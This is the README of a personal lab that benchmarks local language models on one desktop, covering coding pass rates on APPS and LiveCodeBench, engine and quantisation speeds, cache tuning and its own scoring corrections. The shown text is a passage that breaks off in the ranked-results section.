# local-llm-lab

One ordinary desktop - 64 GB DDR5, an RTX 5070 with 12 GB, two NVMe drives, Windows, no Docker - and one rule:
nothing is called fast, good or usable until it has been run here and scored. The lab measures what fits, what is
fast, and what each model actually does on tasks whose answers can be checked by a machine, then keeps the
corrections in the open - including the ones that invalidate its own published numbers. A prediction is recorded
before each run and scored afterwards, including when it is wrong, and a run that cannot be scored is reported
**unscored, never as a zero**.

**Research repositories.** This one, [**local-llm-lab**](https://github.com/kevinelong/local-llm-lab) (public -
models, engines, benchmarks, measurements, corrections); [**harness-lab**](https://github.com/kevinelong/harness-lab)
(private - the layer above the model: agent skill packs, plugin systems, evaluation harnesses, unattended loops,
and a daily reading-only scan of what moved); [**strata**](https://github.com/kevinelong/strata) (private - a Go
9x9 strength lab, unrelated to the inference engine that happens to share the name); and
[**iimage**](https://github.com/kevinelong/iimage) (private - a native Win32 gallery over a real image folder).
`ai_bench` and `image-models-20261020` are local working areas rather than repositories.

**Start here:** [0. Recent results (2026-11-20 -> 11-24)](#0-recent-results-2026-11-20---11-24) |
[0b. Earlier standing note (2026-10-27)](#0b-earlier-standing-note-2026-10-27) |
[1. What we would run today](#1-what-we-would-run-today) |
[2. How to read any number here](#2-how-to-read-any-number-here) |
[3. The numbers](#3-the-numbers) | [4. What we got wrong](#4-what-we-got-wrong) |
[5. Where the numbers come from](#5-where-the-numbers-come-from) |
[6. The mechanics](#6-the-mechanics)

The last fifth of this file is **September 2026 history** - the harness essays and the recommendation for a
32 GB box - collected under one heading, [Background and history](#background-and-history-september-2026).
Nothing there is a current recommendation, and the Reports index at the end is split the same way.

This is a working lab notebook, not a product. Numbers are from one machine - "DARKTEXAS" is what this box
is called - except the rows labelled **laptop** (RTX 4060 Laptop 8 GB, 15.65 GiB RAM, measured 2026-12-28/29),
so treat them as directional. Licence:
[FSL-1.1-MIT](#license) - source-available, **not** OSI open source.

## 0. Recent results (2026-11-20 -> 11-24)

Four things happened this week: a coding benchmark was built and then repaired twice because its own scoring was
wrong; a standing claim about the Strata engine was disproved by installing it; one 7.9 GB model was run on four
engine/quantisation combinations on the same file; and the local coder's limit was measured rather than assumed.

### 0.1 The coding limit, measured at n = 30 per tier

The question was not "can a local model write code" - it can - but **where exactly it stops**. APPS was chosen
because its problems carry an official label (introductory / interview / competition) and stdin/stdout test cases,
so the verdict is produced by running the program, not by reading it:
[`benchmarks/coding-ladder-2026-11-24.py`](benchmarks/coding-ladder-2026-11-24.py). A problem counts only when
**every** test case passes.

| APPS tier, 30 problems each | `qwen3.5-27B` IQ4_XS, ~7 tok/s | `qwen3.5:9b`, fully GPU |
|---|---|---|
| introductory | 18/30 = **60%** (42-75%) | 16/30 = **53%** (36-69%) |
| interview | 21/30 = **70%** (52-83%) | 18/30 = **60%** (42-75%) |
| competition | 6/30 = **20%** (10-37%) | 5/30 = **17%** (7-34%) |

Competition is bounded upward by its own failures - four of the 27B's thirty answers ran into the token budget and
were cut mid-block - so the honest figure there is **20-33%**, not 20%.

**LiveCodeBench v6, which is post-cutoff and therefore not memorised:**

| LCB band | passed | note |
|---|---|---|
| easy (atcoder) | **9/9 = 100%** (27B) | |
| easy (atcoder) | **11/15 = 73%** (9B, mixed sample) | |
| medium (atcoder) | **16/26 = 62%** (27B) | |
| medium (leetcode, functional) | **9/15 = 60%** (27B) | after fixing the argument parser - see 0.2 |
| hard (atcoder) | **1/20 = 5%** (9B) | 16 of 20 truncated: a budget measurement, not capability |

The interface makes no difference - 62% on stdin problems against 60% on functional ones in the same band - so the
cliff is the band, exactly as APPS showed.

**So three things follow, and only three.** The cliff sits at *inventing the algorithm*, not at program size: both
models parse input, write runnable programs and pass multi-case tests at 60-73% where the approach is
recognisable, then fall to about one in five when it must be derived. **The 27B earns nothing measurable** - one to
three problems in thirty, and 4-versus-3 in ten, for 13x the wall time (7 tok/s against ~94) - so on this card the
fast 9B is the right local default for coding. And the thing to route on is the failure *mode*: at competition
level the model returns a plausible constant (`1` where 3 was wanted, `infinity` for 11), which ships silently
where a syntax error would not.

### 0.2 Scoring faults found on the way - three, all mine

No number above was accepted before the harness had been shown to reject a wrong solution and accept a right one,
and even then three published readings had to be withdrawn:

| fault | effect | evidence |
|---|---|---|
| thinking budget counted as failure | interview 2/8 -> **4/8** | five of eight answers were `finish=length` at exactly 3000 tokens with no code emitted |
| whole-string output comparison | introductory 2/8 -> **3/8** | APPS pads expected lines with trailing spaces (`'3\n3 2 0 7 10 14 \n'`); three of six failures were whitespace-only |
| eight problems treated as a level | interview 4/8 -> **21/30 = 70%** | n=8 says 50%, n=30 says 70%; the small sample was 20 points wrong |

The third one is the general lesson: **eight problems cannot locate a level; thirty can.** Two of the three faults
inflated difficulty exactly where it was expected, which is why the check that matters is not "does the score look
plausible" but "can the grader be shown to fail a wrong answer and pass a right one".

### 0.3 One file, four engines - and the model-specific engine that fits it

`Inkling-2-Mini` (unsloth `UD-IQ2_XXS`, 7.9 GB, `inkling2_loop`) on this 12 GB card:

| engine / file | generation | ten-task battery |
|---|---|---|
| **llama.cpp `b12611`, CUDA 13.5** | **67.4 tok/s** | **30/30** |
| Strata 0.1.66, our GGUF | 28.3 tok/s | 27/30 |
| Colibri v2.2.0 (Vulkan) | 23.5 tok/s | 24/30 |
| Colibri v2.2.0 (CUDA) | 17.4 tok/s | - |
| Strata 0.1.66, their own SQ-10 pack | 17.1 tok/s | 24/30 **and a fabricated year** |

Same file, same card, same battery, ~4x spread in speed. The full notes, including the vision path and 32K
context, are in [INKLING-2-MINI-2026-11-21.md](INKLING-2-MINI-2026-11-21.md).

### 0.4 Strata: our own claim was wrong, and their native pack invents

The lab carried *"no evidence `inkling2_loop` support in any version we track"* since 2026-11-21. Installing 0.1.66
disproved it: `strata models import --plan` reads our exact GGUF as `inkling2_loop`, **744 tensors scanned**,
tokenizer present, and the launch fetches a model-specific engine (417 MB) and serves it at 11.0 of 11.9 GiB. The
claim was written from release notes, not from an install - the correction is now the record.

The same install produced the week's sharpest quality result. Strata's own SQ-10 pack (9.75 GiB) leaves ~0.4 GiB
for KV and expert slots on this card, and is the slowest of the three (17.1 tok/s). Asked for the date of the first
crewed landing on the exoplanet Kepler-9d's moon, it answered:

> *"The first crewed landing on the moon of the exoplanet Kepler-9d took place in 2021."*

Our two-bit IQ2_XXS on the same engine refuses correctly. Ten bits per weight bought a confident fabrication where
two bits produced an honest refusal.

### 0.5 Built and verified, not yet scored

[`benchmarks/lcb-ladder-2026-11-24.py`](benchmarks/lcb-ladder-2026-11-24.py) runs LiveCodeBench v6 (175 problems,
**easy 43 / medium 52 / hard 80**, contests dated into 2025, so half of it is post-cutoff). LCB publishes no
Codeforces rating in the released data, so its bands are the only honest difficulty axis available; it grades the
public **and** private cases (the private suite is a zlib+base64 blob) with pass@1 semantics - every case must pass
on the first program. The harness was proven before any model touched it: a hand-written solution passes 3/3 on an
atcoder stdin problem and 3/3 on a leetcode functional one, while a wrong answer, a missing function and a raising
solution each score 0/3. Its ladder runs once the 9B's APPS rungs finish.

## 0b. Earlier standing note (2026-10-27)

- **The re-run landed, and it retires three days of "withdrawn" - with one of its own claims withdrawn.** 21 arms on the
  staged 0.1.47 with the q2_0 pack (13 design + 3 repeats + 5 r1536 re-runs at the probed cache + repeats), **0 void**,
  interleaved 2/16 GiB, one engine at a time, declared caches from a probe (900 and **1536 -> 3000 slots**, 2000 -> 2168).
  Measured, at n = 5 per decode cell: **the engine's own chunk beats a declared 4096 by +7.7-8.3 % prefill** in all three
  cache-matched groups; **prefill rises +21.4 tok/s per GiB of granted resident budget** (r = 0.58 over 30 arms); **reserve
  900 beats 2000 by +0.5-4.4 % prefill** through 3000 slots against 2168. **Decode is not resolvable at this n on this
  pack** - the two best cells repeat to 78.3-99.1 and 72.1-86.3 tok/s, their means 8 % apart with overlapping ranges, and
  decode rises only 1.5 tok/s per GiB (r = 0.31) against an 18-24 % spread. The lend region was **0 of 1,373-2,541 slots
  in all 21 arms** and nothing collapsed, because every arm read *"the file cache can keep them"* (8 of 10 read
  "unbuffered" on 10-26): the 10-26 spread of 4.1-16.6 tok/s decode was the **RAM state**, not the flags, and today the
  same configurations decode 67.9-99.1. The single **87.0** tok/s row is superseded by 85.8 (2 GiB) and 99.1/88.2
  (16 GiB). **`STRATA_STAGE_TRIM=1` on a single card changed nothing** (same 3000 slots, same chunk, 547 vs 604 MiB free).
  Also corrected: **`--resident-budget-gib 16` is a request, not a condition** - it was granted 5.29-10.18 GiB, so the
  "16 GiB" cells are 6-10 GiB cells. Tables, spreads, the closed 1536 caveat and the `--moe-cache-cpu-share` block are in
  [CHUNK-LADDER-AND-RESERVE-2026-10-26.md](CHUNK-LADDER-AND-RESERVE-2026-10-26.md), "Phase 2, measured" and "Revision 2".
- **The withdrawn chunk/reserve arms are now proved void from their own logs, and the harness refuses to repeat it.**
  Ten stored engine logs were read back (no engine started): `chunk-8192` and `chunk-16384` both carry
  `prompt chunk N -> 4096 tokens so its buffers fit in every expert cache`, so the "flat triple" was **4096, 4096, 4096**;
  all ten arms had **0 experts of the prompt's lend region in RAM** (717-2,541 slots lent, none resident); the reserve was
  honoured in every arm (900/2000 MiB as asked, so #4134 did not bite here); and the only two arms the engine recorded as
  *"the file cache can keep them"* are the only two above **20 tok/s decode** (23.1 and 87.0) - the other eight read
  unbuffered and landed at 4.1-16.6. Corrected again by the same readback: the failed 16 GiB repeat started with 131 MiB
  less `nvidia-smi` VRAM than its twin but sized `-> 0 slots` from **1.28 GiB** free against **5.54 GiB**, and it had
  *more* commit free (13.6 vs 4.3 GiB left) - a 0-slot start is a start failure to re-run, not a VRAM verdict. The gate
  (four void rules + commit cooldown + per-arm JSON) and the pre-registered 13-arm interleaved design are in
  [CHUNK-LADDER-AND-RESERVE-2026-10-26.md](CHUNK-LADDER-AND-RESERVE-2026-10-26.md), Addendum 2 and its revision. The
  design now **opens with a two-arm pre-flight**: `--expert-cache 3000` was never granted in any arm we hold (grants
  862-3,049, because the cache is sized and then shrunk to honour the reserve), so the declared cache is taken from what
  the pre-flight was *actually* granted, per reserve, and `--plan phase2` refuses to run without that file.
  **Run on 2026-10-27 after the GPU handoff - see the first bullet of this section for the result.**

- **The two-week audit is written down.** [SHORTLIST-2026-10-26-untried.md](SHORTLIST-2026-10-26-untried.md)
  reconciles **12 scans (10-14 to 10-26) against 9 executed items** and lists what is left, ranked by leverage per
  cost - including four things no feed of ours covers. Read it before choosing the next experiment.
- **The chunk lever can be tested on the engine we already have.** The staged **0.1.47** exposes
  `--prefill CHUNK` ("largest chunk up to 8192 whose buffer the expert cache can lend; `auto:16384` allows bigger"),
  and `strata-q2_0-0.1.47.json` carries `--prefill auto` in its 28 args with the 66 GiB pack intact. So the
  4096/8192/16384 ladder needs **no download and no bump** - three configs, three starts, one long prompt.
  On a 24 GB 5090 D the 16384 rung is **4.2x** the auto 8192 (prefill 217.7 -> 907.9 tok/s at 7.3k, long-prompt
  TTFT ~34 s -> ~8 s, same answers); nobody has published a 12 GB row.
- **The lever that was hiding under both sweeps is `--resident-budget-gib`, and the engine names it.** 2 GiB (the
  config) -> **2.00 GiB** resident, *"the file cache cannot keep them"*, decode 4-23 tok/s. 16 asked -> **10.09 GiB
  page-locked**, *"the file cache can keep them"*, decode **87.0** tok/s in a single arm. That 4-8x is why the flag
  sweeps above were noise: they were measuring the file cache, not the flag. **Now established, with the sign of the
  second half corrected**: the 16-arm re-run of 2026-10-27 reproduces 85.8 at 2 GiB resident and 99.1/88.2 at 16 GiB, and
  puts the resident budget's gain at **+14.5-18.1 % prefill** with no resolvable decode gain - the 10-26 decode spread was
  the file cache's verdict, which flipped between days on the same configs.
- **The chunk ladder and the reserve sweep are withdrawn for a mechanical reason, found the next morning.** The engine
  log carries `prompt chunk 8192 -> 4096 tokens so its buffers fit in every expert cache` for both the 8192 and 16384
  rungs: **the ladder measured one arm three times**, which is why it was flat to 2 %. The variance had its own cause -
  every arm had **0 experts of the prompt's lend region in RAM** (the engine warns prompts then read ~3x slower, #669),
  and the lend region moved from 2,468 slots to 717 between two identical reserve arms. Both effects are unmeasured, and
  the engine names the fix: a larger `--resident-budget-gib`, or `STRATA_STAGE_TRIM=1`.
- **The earlier noise framing was wrong.**
  An identical arm repeated (`--vram-reserve-mib 900`, same config and prompt) returned prefill **987.0** and **122.6**
  tok/s - **8.1x** apart - and across all twelve arms today prefill spans **122.6-987.0** and decode **4.1-23.1**. Any
  flag effect under that is unmeasurable. Cause, in the engine's own words: only **2 GiB** of experts are resident and
  **29.6 GiB** are read unbuffered - *"the file cache cannot keep them"* - so a flag sweep here measures the I/O state.
  Before sweeping these flags again: a resident budget large enough to stop the re-reads (or a page-cache warm-up),
  `n >= 3` **interleaved**, and the granted cache size per arm (a `--expert-cache 3000` request was granted **2,168**).
  See [CHUNK-LADDER-AND-RESERVE-2026-10-26.md](CHUNK-LADDER-AND-RESERVE-2026-10-26.md).
- **Free VRAM at start is now a declared variable** for every engine measurement, beside page file, commit and the cache
  size: it decides what the cache can be.
- **Two claims from the image side were corrected today**, and both had been assumptions in every row: a **negative
  prompt is inert** at cfg 1.0 on distilled models (byte-identical output), and the **sampler is load-bearing for
  text** (`euler`/`simple` 0.75 OCR exact against `dpmpp_2m`/`karras` 0.25 on the same seed).
- **The lab's cheapest open items remain unrun**, in this order: the 13-arm chunk/reserve design above (written, gated,
  and queued behind the image track's GPU handoff), `--moe-cache-cpu-share` at two rungs, `--vram-reserve-mib` 900 vs 1536
  (inside that same design now, at two resident budgets), the cold-vs-cold expert pair (four shortlists old), and the
  cliff test. The Strata bump to 0.2.6/0.1.50 is still **gated on Kevin** (120 pinned digests, eight declarations).

## 1. What we would run today

Distilled from the nine-battery suite (693 checks: events, ledger, paths, ledger2, repo, longctx, repo2,
perf, longctx2) on this box. Each line is a measurement with its run behind it; the [dated reports](#reports)
carry the tables.

- **Best local configuration: Qwen3.6-35B-A3B Q4_K_M on llama.cpp, provisioned** - context 131,072,
  reply cap 32,768, thinking budget 6144, MoE experts on the CPU (`--cpu-moe --load-mode none`).
  **414/414** on the ranking metric, **565/565** on the six-task suite, **692/693** on all nine - one of
  the two best results recorded here, tying the next entry cell for cell, at 1,300-2,700 s per full sweep.
- **A streamed low-bit giant ties it, and is cheaper in RAM.** Qwen3.8-Flash-Next Q2_0 served by Strata -
  a streaming inference engine, not a model - from disk with a 4 GiB resident budget also scores
  **414/414 and 692/693**, cell for cell, and answered a 1,100-item knowledge set **31 % faster in wall
  time** (2,128 s vs 3,078 s). On a 12 GB card that is a real option, not a toy.
- **What the two stacks know: the same.** 88.5 % vs 89.7 % over 1,100 MMLU + GSM8K items - a 1.2-point
  gap against a 1.33-point standard error - and the expected low-bit *recall* penalty did not appear.
  Run a knowledge benchmark before claiming a model is "smarter".
- **Rank on the batteries that discriminate, and read `repo2` beside them.** `events` (76) and `paths` (75)
  are saturated - they split on 5/76 and 3/75 checks across the whole top group - so the metric is the four
  batteries with repeats behind them: `ledger + ledger2 + repo + longctx` = **414 checks**. The other three
  of the nine (`repo2` 55, `perf` 33, `longctx2` 40) are single-sample batteries, so they are reported
  next to the metric rather than folded into it. `repo2` is the one that still separates: 34-48/55 for
  everything except the two leaders at 54/55, whose single miss is the same check.
- **Report each model at the context it can afford, and say which.** 131,072 for the six local models;
  **32,768 for Swift Bonsai 2**, which trips the 0.5 GiB GPU floor during load at 65,536 and above;
  65,536 for Strata. Nothing measured shows the raised context costing a battery.
- **The biggest lever measured on this box is the expert cache, and it is on the GPU side of the ledger.**
  On a staged llama.cpp **b11480** (the first build with `--moe-cache-mib`, PR **#29887**) with
  `--cpu-moe --load-mode none`, decode runs **47.4 / 45.3 / 45.7 / 58.6 / 66.8 / 78.3** tok/s at the
  **0 / 256 / 512 / 1024 / 2048 / 4096 MiB** rungs - **+65 % at 4,096** - with the reasoning letters
  **90/93 at every rung**, so it buys rate and moves no answer. The shape matters as much as the endpoint:
  **nothing to 512 MiB** (at or below no cache), a knee between 512 and 1024, then a near-linear climb, and
  **prefill gains first** (72 -> 101 tok/s by 512 MiB) while decode gains last. Two conditions on the number:
  **assert engagement** - b11480 logs *no* MoE-cache line, so the knob is silent and VRAM per rung (+264 /
  +1,034 / +4,106 MiB, within 10 MiB of the request) is the only proof it is live; and **name the build** -
  b11480 is **LRU**, while **#30637** made it 50/50 SLRU from **b11732**, so this ladder does not transfer.
  At 4,096 the card sits at **11,335 of 12,227 MiB**, so the next rung is a VRAM-floor question, not a rate
  question. Source: `../ai_bench/queue-20261016-shortlist/q2-moe-cache-ladder-20261020.md`.
- **On the Strata track the biggest lever is one config line: `--kv-resident 32768`.** With `--kv int8`,
  `--max-context 65536` and `--resident-budget-gib 2` fixed, keeping KV in VRAM moves the engine's own
  per-request rate from a **median 7.6 tok/s to 69.1 tok/s** (94 requests per arm, distributions not
  overlapping), and a standalone repeat gave **83.0** - **9-11x decode**, with the reasoning letters
  **92/93 in every arm-run**. The flag cannot be passed through the server wrapper (`serve/server.py` never
  mentions it); it belongs in the config's `args` array. **It is conditional on an idle box:** the same arm
  measured **8.1 tok/s** on 2026-10-16, 42 seconds after a 12,838-second Colibri run ended, and the streaming
  control measured 7.2 that day and 7.6 today - so the streaming arm is insensitive to machine state and the
  resident arm is not. State the prior workload with any Strata rate. Source:
  `../ai_bench/queue-20261016-shortlist/q1-kv-residency-20261020.md`.
- **The cache ceiling is a floor value, not a flag value - and the engine clamps rather than refuses.** Ask for
  more than fits and llama.cpp silently grants what fits and serves: a **6,144 MiB** request on this card
  allocated about **5.6 GiB** and left **405-429 MiB** free, which is **89-91 tok/s** but **below the 0.5 GiB
  GPU floor**, so it runs and is not admissible as a lab row. The largest admissible rung is **5,376 MiB**
  (**683 MiB** free, **~83 tok/s**, +75 % against the cache-off control), with 5,632 already failing the floor
  (453 MiB) and 5,120 (911 MiB) safely under it. So: climb to the floor, stop before it, and **say when a run
  was clamped**, because a clamped rung's cache size is not the number in the flag.
  Source: `../ai_bench/queue-20261016-shortlist/q2c-cache-ceiling-20261020.md`.
- **Thread count stops mattering once the cache is on.** Same build, same flags, only `-t` different,
  interleaved direction, n=2 per arm: **+3.5 %** at rung 0 (**t=8 48.80 -> t=16 50.50** tok/s) but **+0.5 %**
  at rung 4096 (**76.51 -> 76.86**). The expert cache takes the work off the CPU, so the extra threads have
  nothing left to parallelise - and at rung 0 the 3.5 % is **inside the arm's own 5.6-7.9 % spread**. `-t 16`
  is therefore not a general default for CPU-MoE runs; `-t 8` remains fine where the cache is on.
  Source: `../ai_bench/queue-20261016-shortlist/q2b-thread-rerun-20261020.md`.
- **The decision track: a 4B and a 9B inside one point, and the RAM upgrade changed nothing.** On
  Bespoke's published 3,880-record suite `nimble` 9B leads `kev4` 4B on the 13-subset macro (0.7565 vs
  0.7442) and on the class-balanced macro (0.7445 vs 0.7395), but **paired, both differences cross zero**
  (95 % CI [-0.0257, +0.0015] and [-0.0189, +0.0092]). Pooled record-level nimble is ahead (McNemar
  p = 0.0058), and by family it is nominally ahead in all three - noul +1.5 (p = 0.20), choice +1.6
  (p = 0.06), score +3.3 (p = 0.13) - yet no family comparison is significant. The binary family even
  splits by metric: nimble +1.1 on accuracy, **kev4 +0.8 on balanced accuracy**. Re-measured after the
  upgrade, all **7,760 records are identical** to the pre-upgrade run, so the suite is platform-invariant.
  Report balanced accuracy, the prediction rate and the majority baseline for skewed subsets, and
  `mean |prediction - target|` for the score family (nimble 0.727, kev4 0.787, lev 0.856, kev0 1.090,
  laya 1.224). Sources: `bespoke-metric-20261010/`, `bespoke-suite-20261010-v1/`.
- **The fastest models fail the hard axes; the fastest *successful* one is not the fastest.** On their
  first sweeps: gpt-oss-20b at 159 s/task but `repo` **0/78** - which is also the starter's own baseline,
  so read it as the suspected lifecycle failure [§2](#2-how-to-read-any-number-here) describes rather than
  a measured limit - and `longctx` 15/40; MiniCPM5-2B at 176 s/task and 122 tok/s with `repo` 43/78. Both
  later reached 377 and 374 on the ranked metric, gpt-oss scoring `repo` 78/78 on a repeat, which is
  exactly the volatility the noise rule warns about and a reason to read any single row of the table in
  [§3](#3-the-numbers) as one sample. The fastest configuration that passes *everything* is Qwen3.6 +
  provisioning at 274 s/task.

Read the numbers in this section the way [§2](#2-how-to-read-any-number-here) says to: the 1-check tie
between the top two, and the 3-check gaps beneath them, are **inside this lab's own noise floor** - they
rank the field, they do not separate it.

## 2. How to read any number here

The process is the product. Every measurement in this repo went through the same loop, and the branches -
not the happy path - are what make the numbers comparable.

```mermaid
flowchart TD
    Q["Question worth answering"] --> PR["Prediction written down<br/>BEFORE the run, scored after"]
    PR --> FR["Instrument + frozen inputs<br/>pinned files, fixed sampling"]
    FR --> G{"Resource gates<br/>free RAM, commit, one workload"}
    G -->|"trip"| STOP["Queue STOPS<br/>the bar is not lowered"]
    G -->|"pass"| EN["Engine loads<br/>build and flags recorded"]
    EN --> RUN["Run: one workload,<br/>artifacts kept, checkpointed"]
    RUN --> SC["Score against the frozen reference"]
    SC --> SAME{"Artifact identical<br/>to the unmodified starter?"}
    SAME -->|"yes"| LIFE["UNSCORED: a lifecycle fact,<br/>not a model verdict"]
    SAME -->|"no"| GAP{"Any transport gap,<br/>or an evaluator that died?"}
    GAP -->|"yes"| UNS["UNSCORED: the survivors are<br/>positional, not a sample"]
    GAP -->|"no"| VERD["Counted: checks, the context<br/>served, and the wall time"]
    VERD --> REP["REPORT.md + status.json<br/>+ frozen evidence in instruments/"]
    LIFE --> REP
    UNS --> REP
    REP --> PRED["Prediction scored -<br/>including when it was wrong"]
    PRED --> N["Notes updated:<br/>what changed, what is next"]
```

- **A prediction goes in before the run and is scored after it.** Every item in the overnight queues has
  its question and its prediction written into `REPORT.md` *before* the engine starts, and the morning
  scores them. Three of the entries in [section 4](#4-what-we-got-wrong) are predictions that failed.
- **One inference workload at a time, and the gates are checked rather than lowered.** 9 GiB free
  physical / 8 GiB commit / 0.5 GiB GPU free before an item, 3 / 2 / 0.5 GiB at runtime. A trip **stops**
  the queue and says so in `status.json`; it never lowers a bar to keep going. The drivers now also refuse
  to start while another measured run holds the inference slot.
- **Compare inside a run, never across runs.** A sweep's rows were produced under one engine build, one
  context, one set of flags; a number from a different session is a lead until it is re-measured here.
- **Know the noise floor before believing a difference.** On the discriminating battery, `ledger2` has
  spanned **19 checks** across six runs of one model (and 14 across five runs of another), and `repo` has
  swung **0-78** on the weakest two. Single-run `ledger2` differences below ~19 checks are noise.
- **Unscored is not zero.** Three distinct ways a run yields a number that is *not* a model verdict: the
  artifact equals the starter's (nothing was written), a transport gap leaves positional survivors, or the
  evaluator exited abnormally. All three are labelled in the record rather than counted as failures.
- **Other people's numbers are leads. Only this box's runs are evidence.** Vendor claims, community
  reports and papers are quoted with their source and treated as leads - the lab's news scans tag each one
  `status: lead` in those files. Several have been contradicted by a run here, and one of ours was
  contradicted by theirs: see [section 4](#4-what-we-got-wrong).

- **Before believing a low score, check it against the starter.** A score equal to the unmodified
  starter's baseline (events 2/76, ledger **7/70**, paths 9/75, ledger2 **62/226**, repo **0/78**,
  longctx 1/40, repo2 0/55, perf 1/33, longctx2 0/40) means the session **never wrote the file** - a
  lifecycle fact, not a model verdict. Four published readings were corrected by this rule. Hash the
  artifact against the starter to settle it; `clean_finish` cannot tell you.
- **`clean_finish`, `exit 143` and `quota_unknown` are not failures** - all three appear on 70/70 runs.
  Correctness is `evaluation.passed`, and a session killed at its wall *after* the artifact was complete
  still scores full marks.
- **Run repeats before concluding anything.** One model has produced 62-226 on `ledger2` (a no-op and a
  perfect run), another 144-203, and `repo` has swung 0-78 on one model. Single runs are samples.
- **Use the RTX 5070 and nothing else.** The Arc iGPU does work through Ollama's Vulkan backend but
  delivers **0.39x** the discrete card (100.8 vs 260.5 tok/s) while spilling to system RAM, and the NPU
  has no path in any engine here. The iGPU is at best a second device for small decision/embedding work.
- **Keep the floors.** 9 GiB free physical / 8 GiB commit headroom / 0.5 GiB GPU free before an item;
  3 / 2 / 0.5 GiB during it; one inference workload at a time. A trip is a measurement against the floor,
  not a reason to move it - the one deliberate loosening in this record (a 6 GiB worker-private cap) is
  named in [§6](#6-the-mechanics) with its date, and nothing else has been lowered.

**A prompt rate carries its granted cap.** An engine picks a chunk cap from the card, and the cap **moves between
engine versions on the same card**: 0.1.59 auto-capped at **17,664** and 0.1.60 at **17,920**, and the step at the cap
moved one thread's four cells **+6.2 % / +19.7 % / -9.3 % / -9.3 %**. So a prompt rate quoted without the cap it ran
under is not comparable to one quoted with a different cap, and an A/B whose arms land on different sides of the step
measures the step. The field is `auto_cap_tokens` in
[DECLARATION-TEMPLATE.md](DECLARATION-TEMPLATE.md).
**2026-12-13/14 declarations** add the Strata 0.2.30/0.2.31 release blocks (§1b), the qwen4exp 406K-recall
VOID on builds `>= b13159` (`#34698`), the CUDA-graph BF16 dtype VOID (`#34681`), build-pair KLD (`#34491`),
the decision-span cap (`#34514`), tile/sparse FA quants (`#31234`), `GGML_CUDA_NORM_Q8` (`#34122`),
MoE-cache-in-graph + drafter VOID (`#34508`), the MoE-cache PR declarations (`#34602`, `#34267`, `#34635`,
`#33425`), first-request `pcie_frac`, tool-call argument order, compiler minor, and the two-property
tool-call assertion now checked in `benchmarks/compare_bonsai_packing_20260922.py`. The second 12-14 scan
(`NEWS-2026-12-14b.md`) adds the `b13298`/`b13299` build-gate declarations, `#33343` AVX-VNNI untagged rule,
`#34730`/`#34731`/`#34744`, the Strata `#9828`/`#9816`/`#9802`/`#9812`/`#9777`/`#9810` readbacks, and the
ComfyUI `v0.49.0` tag-only / `#18447` dynamic-VRAM declarations (§6, §9, §12). The 12-15 scan
(`NEWS-2026-12-15.md`) moves the llama.cpp gate to `b13327`/`b13332`/`b13333` (the AVX-VNNI Q4_K GEMM `#33343`
and the Hadamard-folded Qwen4-Exp enable `#34647` are IN `b13327`; `#34202`/`#34769`/`#34340`/`#33137` untagged),
adds the `#34755` layers-spilled-to-RAM Windows CUDA VOID window (`b13043..b13265`), the `#34757` hybrid
`--cache-reuse` rule, the `#34774`/`#34777` readbacks, the Strata **`answer_room`** declaration (documented
default: thinking wrapped at 25 % cap left / 75 % context when no budget) with the `#9847`/`#9854`/`#9848`/`#9857`
readbacks, the ComfyUI `v0.49.0` release and `#18469`/`#18470` silent Qwen-Image faults, and the Majorana
README-only revision move (§6, §12). The 12-16 scan (`NEWS-2026-12-16.md`) moves the llama.cpp gate to
**`v1.2.0` / `>= b13368`** (v1.2.0 tag commit `7b923e60a`; newest `b13373` carries `#33130`/`#34791`/`#32303`
`--cache-disk`; `#34173`/`#34267`/`#34883`/`#34074` untagged), adds the `#34831`/`#34863` `-sm tensor` embedded-MTP
VOID, `#34846` heterogeneous tensor-split VOID, `#34872`/`#34873` prompt-cache-evicts-state rule, `#34885`/`#34910`
unified-KV `seq_cp` shift, `#34913` DSV4.1 short-ubatch rule, `#34856`/`#34860` GGUF metadata poison-table and
`#34834` Q2_0 quantizer arithmetic, rewrites the Strata declaration for **v0.2.32/v0.2.33** (app 0.2.33, Control
0.1.83, engines 0.1.83; RTX 5070 12 GB Compact table; DFlash2 `.strata` fix; `STRATA_QWEN4_STRP_PROFILE`
identity note; `#9949`/`#9982`/`#9955` readbacks), adds the Ollama `#20513`/`#20507` merges and tool-schema shapes
(`#20552`/`#20580`), the ComfyUI `v0.49.1` tag-only 404 / `#18501` warm-vs-cold SDXL seed rule, and the
malicious-GGUF template rule from JFrog (2026-12-15) (§6, §9, §12). The second 12-16 scan
(`NEWS-2026-12-16b.md`) moves the llama.cpp gate to the newest tag **`b13385`** (published 18:50Z, tree
`451ada150`; `#33695` Qwen4 DFlash2 tap fix first in `b13382`, `#34911` per-device MoE-cache binding first in
`b13385`; `#32159` CUDA one-column `MUL_MAT_ID` over-store untagged), adds the **qwen4exp multi-slot `////` VOID
(`#34920`, `-np > 1`/`-kvu` on builds from `b13267`)** and the 2-GPU tensor-split+MTP `LLAMA_SHARE_COMPUTE_BUFFERS=0`
rule (`#34943`), the Strata 0.1.83 `#9993` Xid 31 / `#10004` Windows update / `#10011`+`#9984` AMD regression /
`#9857` tool-call cache readbacks, the Ollama `#20569`/`#20571`/`#20582`/`#20583` lines and `v0.40.23-rc3`, the
ComfyUI `v0.49.2` tag-only 404 / `#18527` SM90+SM10X Windows cuDNN attention / `#18517`/`#18518`/`#18512` rules,
and the `Qwen4-27B-A3B-Coder` prune lead (§6, §9, §12).

## 3. The numbers

### The ranked batteries

The ranking metric is the discriminating subset - `ledger + ledger2 + repo + longctx` = **414 checks** -
because `events` (76) and `paths` (75) are saturated: they split on 5 and 3 checks respectively across the
whole top group. Each row carries the **context it was actually served**, which is a lab rule: nothing
measured shows the raised context costing a battery, and one model cannot take it at all.

| configuration | context served | ranked metric (414) | all nine batteries (693) |
|---|---|---|---|
| Qwen3.6-35B-A3B Q4_K_M, provisioned (`ext-v12`) | 131,072 | **414** | **692** |
| Qwen3.8-Flash-Next Q2_0, Strata, 4 GiB resident, streamed | 65,536 | **414** | **692** |
| Qwen3.6-35B-A3B (`ctx-v8`, the first provisioned sweep) | 131,072 | 411 | - |
| Kolibri-1 78B (two runs, identical per task) | 131,072 | 400 | - |
| Nemotron (394 and 393 across two runs) | 131,072 | 393-394 | - |
| Swift Bonsai 2, the declared context exemption | 32,768 | 379 | - |
| gpt-oss-20b | 131,072 | 377 | - |
| MiniCPM5-2B | 131,072 | 374 | - |

The two perfect rows are the only ones at 414, and they tie **cell for cell** on all nine batteries: a
20 GB fully-resident MoE and a streamed 2-bit giant that keeps 4 GiB resident.

Three things this table is not. It is **one run per row** (two where a row says so); the battery most of it
rests on, `ledger2`, moves by up to 19 checks between runs of a single model (§2), so the 3-check gaps -
